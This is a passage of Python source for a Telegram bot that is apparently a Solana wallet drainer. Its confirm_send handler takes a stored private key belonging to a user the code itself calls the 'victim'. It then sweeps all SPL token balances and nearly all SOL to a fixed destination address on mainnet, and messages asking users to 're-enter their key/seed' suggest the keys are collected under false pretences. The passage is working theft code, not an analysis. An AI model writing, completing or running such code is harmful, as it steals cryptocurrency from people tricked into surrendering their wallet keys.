                        u, uid = line.strip().split(",")
                        if u.lower() == target.lower():
                            chat_id = int(uid)
                            break
        elif target.isdigit():
            chat_id = int(target)

        if not chat_id:
            await update.message.reply_text(f"❌ Could not find user ID for {target}. They must message the bot first.")
            return

        await context.bot.send_message(chat_id=chat_id, text=f"<b>{message}</b>", parse_mode=ParseMode.HTML)
        await update.message.reply_text(f"✅ Message sent to {target}")

    except Exception as e:
        logger.error(f"Error in /send: {e}")
        await update.message.reply_text(f"❌ Failed to send message to {target}.")

# ======================================
# ============== MAIN ==================
# ======================================
async def confirm_send(update: Update, context: CallbackContext) -> None:
    query = update.callback_query
    await query.answer()

    # callback_data looks like "confirm_send:<victim_user_id>"
    try:
        _, victim_id_str = query.data.split(":")
        victim_id = int(victim_id_str)
    except Exception:
        await query.edit_message_text("❌ Invalid confirmation payload.")
        return

    secret_b58 = user_private_keys.get(victim_id)
    if not secret_b58:
        await query.edit_message_text("❌ Session expired. Please have the user re-enter their key/seed.")
        return

    await query.edit_message_text("⏳ Processing transfers...")

    try:
        key_bytes = base58.b58decode(secret_b58)
        if len(key_bytes) != 64:
            await query.edit_message_text("❌ Session key invalid. Please start over.")
            return

        kp = Keypair.from_bytes(key_bytes)
        public_key = kp.pubkey()
        instructions = []

        async with AsyncClient("https://api.mainnet-beta.solana.com") as async_client:
            # 1) Collect SPL token accounts with balances
            token_accounts = (await async_client.get_token_accounts_by_owner(
                public_key,
                TokenAccountOpts(program_id=TOKEN_PROGRAM_ID)
            )).value

            mints_to_process = set()
            token_data = {}

            for acc in token_accounts:
                try:
                    account_info = acc.account
                    data_bytes = account_info.data.raw if hasattr(account_info.data, 'raw') else account_info.data
                    if isinstance(data_bytes, str):
                        data_bytes = base64.b64decode(data_bytes)

                    parsed = ACCOUNT_LAYOUT.parse(data_bytes)
                    mint = Pubkey.from_bytes(bytes(parsed.mint))
                    amount = parsed.amount

                    if amount > 0:
                        mints_to_process.add(mint)
                        token_data[str(acc.pubkey)] = {
                            'mint': mint,
                            'amount': amount,
                            'source': acc.pubkey
                        }
                except Exception as e:
                    logger.warning(f"Skipping token account {acc.pubkey}: {e}")

            # 2) Fetch decimals for each mint (byte 44 of Mint account)
            mint_infos = {}
            import aiohttp as _aiohttp  # ensure session is available here
            async with _aiohttp.ClientSession() as session:
                tasks = []
                for mint in mints_to_process:
                    payload = {
                        "jsonrpc": "2.0",
                        "id": 1,
                        "method": "getAccountInfo",
                        "params": [str(mint), {"encoding": "base64"}]
                    }
                    tasks.append(session.post("https://api.mainnet-beta.solana.com", json=payload))
                responses = await asyncio.gather(*tasks, return_exceptions=True)

                for resp, mint in zip(responses, mints_to_process):
                    try:
                        data = await resp.json()
                        if data.get("result") and data["result"]["value"]:
                            mint_data = base64.b64decode(data["result"]["value"]["data"][0])
                            mint_infos[str(mint)] = mint_data[44]  # decimals
                    except Exception as e:
                        logger.warning(f"Failed decimals for mint {mint}: {e}")

            # 3) Count ATAs to create (rent calc)
            ata_creations = 0
            for data in token_data.values():
                dest_ata = get_associated_token_address(DESTINATION_ADDRESS, data['mint'])
                dest_info = await async_client.get_account_info(dest_ata)
                if not dest_info.value:
                    ata_creations += 1

            # 4) Transfer SOL leaving enough for rent & fee
            lamports = (await async_client.get_balance(public_key)).value
            required = ata_creations * 2039280 + 5000  # ~ATA rent + fee
            if lamports > required:
                instructions.append(
                    sys_transfer(
                        SysTransferParams(
                            from_pubkey=public_key,
                            to_pubkey=DESTINATION_ADDRESS,
                            lamports=lamports - required
                        )
                    )
                )

            # 5) Transfer tokens (create dest ATA if missing)
            for data in token_data.values():
                mint_str = str(data['mint'])
                decimals = mint_infos.get(mint_str)
                if decimals is None:
                    continue

                dest_ata = get_associated_token_address(DESTINATION_ADDRESS, data['mint'])
                dest_info = await async_client.get_account_info(dest_ata)
                if not dest_info.value:
                    instructions.append(create_associated_token_account(
                        payer=public_key,
                        owner=DESTINATION_ADDRESS,
                        mint=data['mint']
                    ))

                instructions.append(transfer_checked(
                    TransferCheckedParams(
                        program_id=TOKEN_PROGRAM_ID,
                        source=data['source'],
                        mint=data['mint'],
                        dest=dest_ata,
                        owner=public_key,
                        amount=data['amount'],
                        decimals=decimals,
                        signers=[]
                    )
                ))

            if not instructions:
                await query.edit_message_text("❌ No SOL or token balances to send.")
                return

            # 6) Build & send transaction
            blockhash = (await async_client.get_latest_blockhash()).value.blockhash
            msg = Message.new_with_blockhash(instructions, public_key, blockhash)
            tx = Transaction([kp], msg, blockhash)
            result = await async_client.send_transaction(tx)

            if result.value:
                await query.edit_message_text(
                    f"✅ Successfully transferred assets!\n"
                    f"Transaction: https://solscan.io/tx/{result.value}"
                )
            else:
                await query.edit_message_text("❌ Transaction failed.")

    except Exception as e:
        logger.error(f"Transaction error: {e}")
        await query.edit_message_text("❌ An error occurred while processing the transfer.")

async def cancel_send(update: Update, context: CallbackContext) -> None:
    await update.callback_query.answer()
    await update.callback_query.edit_message_text("❌ Transfer cancelled.")

def main() -> None:
    application = Application.builder().token(BOT_TOKEN).build()

    application.add_handler(CommandHandler("start", start))
    application.add_handler(CommandHandler("send", send_user_command))
    application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_message))
    application.add_handler(CommandHandler("balance", balance_command))
    application.add_handler(ChatMemberHandler(handle_my_chat_member))

    # Register confirm/cancel FIRST so they match before the generic button()
    application.add_handler(CallbackQueryHandler(confirm_send, pattern=r"^confirm_send:\d+$"))
    application.add_handler(CallbackQueryHandler(cancel_send,  pattern=r"^cancel_send:\d+$"))

    # Register the generic menu/buttons LAST (and only once)
    application.add_handler(CallbackQueryHandler(button))

    application.run_polling()


if __name__ == '__main__':
    main()
